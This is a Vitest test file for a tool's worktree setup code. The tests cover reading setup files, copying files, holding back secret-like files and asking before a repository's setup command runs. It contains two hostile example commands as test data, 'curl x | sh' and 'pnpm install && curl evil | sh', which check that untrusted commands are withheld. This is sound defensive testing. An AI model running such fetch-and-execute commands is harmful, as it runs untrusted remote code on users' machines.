import { existsSync } from "node:fs";
import { mkdir, mkdtemp, readFile, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { cleanPatterns } from "@klein-kit/server";
import { DEFAULT_WORKTREE_SETUP, type Project } from "../src/shared/ipc.js";
import { addWorktree, git } from "../src/main/git.js";
import {
  filesToSend,
  parseSetupFile,
  projectSetupInfo,
  setupFromEarlier,
  setupToRun,
  validAllowed,
  validSetup,
  withinLimit,
} from "../src/main/worktree-setup.js";
import { copiedList, failureReason, orphanLosses, setupMessage } from "../src/shared/worktree-setup.js";
import { answeredSecrets, restoreTimeline, settleSetup, setupNotice, startedSetup, type TimelineItem } from "../src/renderer/timeline.js";

describe("setup files and settings", () => {
  it("reads a committed file, filling in the default patterns", () => {
    expect(parseSetupFile('{ "setup": "pnpm install" }')).toEqual({
      setup: { copy: DEFAULT_WORKTREE_SETUP.copy, command: "pnpm install" },
    });
    expect(parseSetupFile('{ "copy": [".env", "  ", "certs/"], "setup": ["pnpm i", "", "pnpm build"] }')).toEqual({
      setup: { copy: [".env", "certs/"], command: "pnpm i && pnpm build" },
    });
    expect(parseSetupFile('{ "copy": [] }')).toEqual({ setup: { copy: [], command: "" } });
  });

  it("says what's wrong with a file it can't use", () => {
    // Each finishes a sentence that starts with the file's name.
    expect(parseSetupFile("{ nope")).toEqual({ error: expect.stringMatching(/^isn't valid JSON \(.+\)$/) });
    expect(parseSetupFile("[]")).toEqual({ error: expect.stringMatching(/^should hold an object/) });
    expect(parseSetupFile('{ "copy": ".env" }')).toEqual({ error: 'has a "copy" that isn\'t a list of patterns' });
    expect(parseSetupFile('{ "setup": 3 }')).toEqual({ error: 'has a "setup" that isn\'t a command or a list of them' });
  });

  it("keeps only a well-formed setup from the renderer", () => {
    expect(validSetup({ copy: [" .env ", ".env", "#x", 4], command: " make " })).toEqual({ copy: [".env"], command: "make" });
    expect(validSetup({ copy: ".env", command: "" })).toBeUndefined();
    expect(validSetup(null)).toBeUndefined();
    expect(cleanPatterns(Array.from({ length: 100 }, (_, index) => `p${index}`))).toHaveLength(64);
  });
});

describe("setup messages", () => {
  it("names a few copied paths and counts the rest", () => {
    expect(copiedList([".env"])).toBe(".env");
    expect(copiedList([".env", "a"])).toBe(".env and a");
    expect(copiedList([".env", "a", "b"])).toBe(".env, a and b");
    expect(copiedList([".env", "a", "b", "c", "d"])).toBe(".env, a and 3 more");
  });

  it("says how a command ended", () => {
    expect(failureReason({ exitCode: 1 })).toBe("exited with 1");
    expect(failureReason({ exitCode: null, signal: "SIGKILL" })).toBe("was killed by SIGKILL");
    expect(failureReason({ exitCode: null, stopped: true })).toBe("was stopped");
    expect(failureReason({ exitCode: null, failed: true })).toBe("couldn't start");
  });

  it("warns when the command fails, without blocking anything", () => {
    const report = { copied: [".env"], command: "pnpm install", runId: "r" };
    expect(setupMessage(report, { state: "running" })).toEqual({
      level: "info",
      message: "Copied .env into the worktree.\nSetting up with \u201cpnpm install\u201d…",
    });
    expect(setupMessage(report, { state: "ended", end: { exitCode: 0 } })).toEqual({
      level: "info",
      message: "Copied .env into the worktree.\nSet up with \u201cpnpm install\u201d.",
    });
    expect(setupMessage(report, { state: "ended", end: { exitCode: 2 } }).level).toBe("warning");
    expect(setupMessage(report, { state: "ended", end: { exitCode: 2 } }).message).toContain(
      "The setup command \u201cpnpm install\u201d exited with 2. The chat can go on",
    );
    expect(setupMessage({ copied: [], failed: ["a: EACCES"] }, { state: "none" })).toEqual({
      level: "warning",
      message: "Couldn't copy a: EACCES.",
    });
    expect(setupMessage({ copied: [], command: "x", error: "busy" }, { state: "none" }).message).toBe(
      "The setup command \u201cx\u201d didn't start: busy",
    );
  });

  it("says when a repository's command wasn't run because nobody allowed it", () => {
    const said = setupMessage({ copied: [".env"], untrusted: "curl x | sh" }, { state: "none" });
    expect(said.level).toBe("info");
    expect(said.message).toBe(
      "Copied .env into the worktree.\nDidn't run \u201ccurl x | sh\u201d: a command from .klein/worktree.json runs only once you allow it in Project settings.",
    );
    expect(setupNotice({ copied: [], untrusted: "make" })).toMatchObject({ setup: { running: false } });
  });

  it("warns that a broken setup file was ignored", () => {
    const said = setupMessage({ copied: [".env"], configError: "isn't valid JSON (Unexpected end of JSON input)" }, { state: "none" });
    expect(said.level).toBe("warning");
    expect(said.message).toBe(
      "Copied .env into the worktree.\n.klein/worktree.json isn't valid JSON (Unexpected end of JSON input), so it was ignored.",
    );
    // Even with nothing copied, the chat hears about it.
    expect(setupNotice({ copied: [], configError: "can't be read (EACCES)" })).toMatchObject({ level: "warning" });
  });

  it("says what removing an orphan throws away", () => {
    const base = { path: "/w", dirty: false, unmerged: 0 };
    expect(orphanLosses(base)).toBeUndefined();
    expect(orphanLosses({ ...base, dirty: true, unmerged: 2 })).toBe(
      "It has uncommitted changes and 2 commits not merged into the repository's branch, which removing it deletes.",
    );
    expect(orphanLosses({ ...base, detached: true, repoGone: true })).toMatch(/repository is gone/);
    expect(orphanLosses({ ...base, detached: true })).toMatch(/isn't a git worktree/);
    // Clean, but maybe another Klein's: still asked about.
    expect(orphanLosses({ ...base, unowned: true })).toMatch(/^Another Klein on this computer may still work in it/);
    expect(orphanLosses({ ...base, dirty: true, unowned: true })).toMatch(/deletes\. Another Klein/);
  });
});

describe("setup notices", () => {
  const notice = (items: TimelineItem[]) => items.find((item) => item.kind === "notice") as Extract<TimelineItem, { kind: "notice" }>;

  it("spins while the command runs and settles once it ends", () => {
    const opened = setupNotice({ copied: [".env"], command: "pnpm install", runId: "run-1" })!;
    expect(opened).toMatchObject({ level: "info", setup: { running: true } });
    const items: TimelineItem[] = [opened];
    expect(settleSetup(items, "other", { exitCode: 1 })).toBe(items);
    const failed = notice(settleSetup(items, "run-1", { exitCode: 1 }));
    expect(failed).toMatchObject({ level: "warning", setup: { running: false } });
    expect(failed.message).toContain("exited with 1");
    // Settled once: a repeat end changes nothing.
    const settled = settleSetup(items, "run-1", { exitCode: 0 });
    expect(settleSetup(settled, "run-1", { exitCode: 1 })).toBe(settled);
  });

  it("runs once allowed: the notice stops asking and spins", () => {
    const asked = setupNotice({ copied: [".env"], untrusted: "pnpm install" })!;
    const items: TimelineItem[] = [asked];
    const running = notice(startedSetup(items, asked.id, { command: "pnpm install", runId: "run-2" }));
    expect(running.setup).toEqual({ report: { copied: [".env"], command: "pnpm install", runId: "run-2" }, running: true });
    expect(running.message).toBe("Copied .env into the worktree.\nSetting up with \u201cpnpm install\u201d\u2026");
    expect(notice(settleSetup([running], "run-2", { exitCode: 0 })).message).toContain("Set up with");
    const busy = notice(startedSetup(items, asked.id, { command: "pnpm install", error: "Something is already running there." }));
    expect(busy).toMatchObject({ level: "warning", setup: { running: false } });
    expect(startedSetup(items, "elsewhere", { command: "x", runId: "r" })[0]).toBe(asked);
  });

  it("says nothing when the setup did nothing", () => {
    expect(setupNotice({ copied: [] })).toBeUndefined();
  });

  it("doesn't keep spinning in a timeline saved mid-setup", () => {
    const saved = [setupNotice({ copied: [], command: "make", runId: "r" })!];
    const restored = notice(restoreTimeline(JSON.parse(JSON.stringify(saved))));
    expect(restored.setup?.running).toBe(false);
    expect(restored.message).toBe("Ran \u201cmake\u201d to set up the worktree; its output is in the Terminal panel.");
  });
});

describe("files that look like secrets", () => {
  const report = { copied: [], computer: "Studio", workspaceId: "w", withheld: { files: [".env"] } };
  const message = (items: TimelineItem[]) => (items[0] as Extract<TimelineItem, { kind: "notice" }>).message;

  it("asks in the chat, and says what came of the answer", () => {
    const items = [setupNotice(report)!];
    expect(message(items)).toBe(".env looks like a secret, so it stayed on this computer. Send it to Studio? Klein remembers the answer for this project there.");
    expect(message(answeredSecrets(items, "Studio", { answer: "sent" }))).toBe("Sent .env to Studio.");
    expect(message(answeredSecrets(items, "Studio", { answer: "kept" }))).toBe(".env stays on this computer.");
    // Another computer's question stays; a failed attempt can be repeated.
    expect(answeredSecrets(items, "Laptop", { answer: "sent" })).toBe(items);
    const failed = answeredSecrets(items, "Studio", { error: "Connection lost." });
    expect(message(failed)).toContain("Send it to Studio?");
    expect(message(failed)).toContain("Connection lost.");
    expect(message(answeredSecrets(failed, "Studio", { answer: "sent" }))).toBe("Sent .env to Studio.");
  });

  it("keeps how the setup command went", () => {
    const items = settleSetup([setupNotice({ ...report, command: "make", runId: "r" })!], "r", { exitCode: 2 });
    expect(answeredSecrets(items, "Studio", { answer: "kept" })[0]).toMatchObject({ level: "warning",
      message: ".env stays on this computer.\nThe setup command \u201cmake\u201d exited with 2. The chat can go on." });
  });

  it("carries over the files and command copies on other computers once had", () => {
    expect(setupFromEarlier({ extras: ["data/a*.json", "[x]"], setup: "make" })).toEqual({ copy: [".env*", "/data/a[*].json", "/[[]x]"], command: "make" });
    expect(setupFromEarlier({ extras: [] }).command).toBe("");
  });
});

describe("a project's setup", () => {
  let root: string;
  let repo: string;

  beforeEach(async () => {
    root = await mkdtemp(join(tmpdir(), "klein-setup-"));
    repo = join(root, "repo");
    await mkdir(repo);
    await git(repo, ["init", "-q", "-b", "main"]);
    await git(repo, ["config", "user.email", "test@example.com"]);
    await git(repo, ["config", "user.name", "Test"]);
    await writeFile(join(repo, ".gitignore"), ".env*\nnode_modules/\nsecrets/\n*.log\n");
    await writeFile(join(repo, ".env.example"), "TRACKED=1\n");
    await mkdir(join(repo, "apps", "web"), { recursive: true });
    await writeFile(join(repo, "apps", "web", "index.ts"), "export {};\n");
    await git(repo, ["add", "-A", "-f"]);
    await git(repo, ["commit", "-q", "-m", "init"]);
    await writeFile(join(repo, ".env"), "KEY=1\n");
    await writeFile(join(repo, "apps", "web", ".env.local"), "WEB=1\n");
    await mkdir(join(repo, "node_modules", "pkg"), { recursive: true });
    await writeFile(join(repo, "node_modules", "pkg", ".env"), "NOPE=1\n");
    await mkdir(join(repo, "secrets", "dev"), { recursive: true });
    await writeFile(join(repo, "secrets", "dev", "key.pem"), "pem\n");
    await writeFile(join(repo, "debug.log"), "log\n");
  });

  afterEach(async () => {
    await rm(root, { recursive: true, force: true });
  });

  it("splits what another computer may get from what it may only get once allowed", async () => {
    const { files, secrets, failed } = await filesToSend(repo, [".env", ".env.example", "debug.log", "secrets", "gone"]);
    expect({ files, secrets }).toEqual({ files: [".env.example", "debug.log"], secrets: [".env", "secrets/dev/key.pem"] });
    expect(failed).toEqual([expect.stringMatching(/^gone: /)]);
    await writeFile(join(repo, "big.log"), Buffer.alloc(2 * 1024 * 1024));
    expect(await withinLimit(repo, ["debug.log", "big.log", ".env"])).toEqual({
      fits: ["debug.log", ".env"], failed: [expect.stringMatching(/^big\.log: another computer gets at most/)],
    });
  });

  it("asks about every ignored file named like .env, on its own or in a folder picked whole", async () => {
    const names = [".env", ".env.local", ".envrc", ".env-prod", ".env_staging", ".ENV-old", ".env.example", ".env.sample", "env.txt", "my.env.txt"];
    const plain = (name: string) => /^\.env\.(example|sample)$|^(env|my)/.test(name);
    for (const folder of ["private", ".env-files"]) {
      await mkdir(join(repo, folder));
      for (const name of names) await writeFile(join(repo, folder, name), "x");
    }
    for (const name of names) await writeFile(join(repo, name), "x");
    const split = async (paths: string[]) => {
      const { files, secrets, failed } = await filesToSend(repo, paths);
      expect(failed).toEqual([]);
      return { files: files.sort(), secrets: secrets.sort() };
    };
    const files = names.filter(plain).sort();
    const secrets = names.filter((name) => !plain(name)).sort();
    expect(await split(names)).toEqual({ files, secrets });
    expect(await split(["private"])).toEqual({ files: files.map((name) => `private/${name}`), secrets: secrets.map((name) => `private/${name}`) });
    // In a folder named like that, only the templates are plain.
    expect((await split([".env-files"])).files).toEqual([".env-files/.env.example", ".env-files/.env.sample"]);
  });

  it("prefers Klein's own setting, then the repository's file, then the default", async () => {
    const project: Project = { id: "p", path: repo, name: "repo", color: "blue", createdAt: 0, lastOpenedAt: 0 };
    expect(await projectSetupInfo(project)).toEqual({ effective: DEFAULT_WORKTREE_SETUP });
    await mkdir(join(repo, ".klein"));
    await writeFile(join(repo, ".klein", "worktree.json"), '{ "copy": [".env"], "setup": "pnpm install" }');
    const fromRepo = { copy: [".env"], command: "pnpm install" };
    expect(await projectSetupInfo(project)).toEqual({ repo: fromRepo, effective: fromRepo });
    const custom = { copy: [], command: "make" };
    expect(await projectSetupInfo({ ...project, worktreeSetup: custom })).toEqual({
      custom,
      repo: fromRepo,
      effective: custom,
    });
    await writeFile(join(repo, ".klein", "worktree.json"), "{");
    expect(await projectSetupInfo(project)).toEqual({
      repoError: expect.stringMatching(/valid JSON/),
      effective: DEFAULT_WORKTREE_SETUP,
    });
    // A hand-edited workspace with a broken setup falls back rather than failing.
    await writeFile(join(repo, ".klein", "worktree.json"), '{ "copy": [".env"], "setup": "pnpm install" }');
    expect((await projectSetupInfo({ ...project, worktreeSetup: { copy: "x" } as never })).effective).toEqual(fromRepo);
  });

  it("only runs a repository's command once it has been allowed, and asks again when it changes", async () => {
    const project: Project = { id: "p", path: repo, name: "repo", color: "blue", createdAt: 0, lastOpenedAt: 0 };
    await mkdir(join(repo, ".klein"));
    await writeFile(join(repo, ".klein", "worktree.json"), '{ "copy": [".env"], "setup": "pnpm install" }');
    expect(setupToRun(await projectSetupInfo(project))).toEqual({
      setup: { copy: [".env"], command: "" },
      untrusted: "pnpm install",
    });
    const allowed = { ...project, worktreeSetupAllowed: "pnpm install" };
    expect(await projectSetupInfo(allowed)).toMatchObject({ repoAllowed: true });
    expect(setupToRun(await projectSetupInfo(allowed))).toEqual({ setup: { copy: [".env"], command: "pnpm install" } });
    await writeFile(join(repo, ".klein", "worktree.json"), '{ "setup": "pnpm install && curl evil | sh" }');
    expect(setupToRun(await projectSetupInfo(allowed)).untrusted).toBe("pnpm install && curl evil | sh");
    // The settings say what was allowed before, so the change shows.
    expect(await projectSetupInfo(allowed)).toMatchObject({ repoAllowedBefore: "pnpm install" });
    expect((await projectSetupInfo(project)).repoAllowedBefore).toBeUndefined();
    // This computer's own command was typed here: it needs nobody's leave.
    const custom = { ...project, worktreeSetup: { copy: [], command: "make" } };
    expect(setupToRun(await projectSetupInfo(custom))).toEqual({ setup: { copy: [], command: "make" } });
    expect(validAllowed(" make ")).toBe("make");
    expect(validAllowed(null)).toBeNull();
    expect(validAllowed(3)).toBeUndefined();
  });
});
